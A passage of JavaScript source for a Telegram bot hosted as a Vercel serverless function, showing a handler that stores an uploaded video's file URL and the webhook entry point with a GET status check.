      fileUrl = `https://api.telegram.org/file/bot${BOT_TOKEN}/${file.file_path}`;
    } catch (e2) { fileUrl = null; }
  }
  if (!fileUrl) return ctx.reply('❌ Video URL resolve failed.');

  GLOBAL_VIDEO = { url: fileUrl, fileId: video.file_id };
  delete userStates[chatId];
  return ctx.reply(
    `✅ *Video set!*\n\n🔗 ${fileUrl.slice(0, 80)}...\n🎬 ${video.duration}s · ${(video.file_size/1024/1024).toFixed(1)}MB`,
    { parse_mode: 'Markdown', ...buildReelSetterMenu() }
  );
}

// ============================================================
// VERCEL HANDLER
// ============================================================
module.exports = async (req, res) => {
  if (req.method === 'GET') {
    const status = {
      version: '4.2',
      bot: !!bot,
      botToken: !!BOT_TOKEN,
      domain: DOMAIN || null,
      adminChat: !!ADMIN_CHAT_ID,
      webhookSet: _webhookSet,
    };
    return res.status(200).json(status);
  }

  if (req.method !== 'POST') return res.status(405).send('Method not allowed');

  if (!bot) {
    console.error('❌ Webhook POST received but bot not initialized');
    return res.status(200).send('Bot not initialized — check BOT_TOKEN');
  }

  try { await ensureWebhook(); } catch (e) { console.error('ensureWebhook err:', e.message); }

  try {
    await bot.handleUpdate(req.body);
    res.status(200).send('OK');
  } catch (e) {
    console.error('handleUpdate err:', e.message, e.stack);
    res.status(200).send('OK');
  }
};
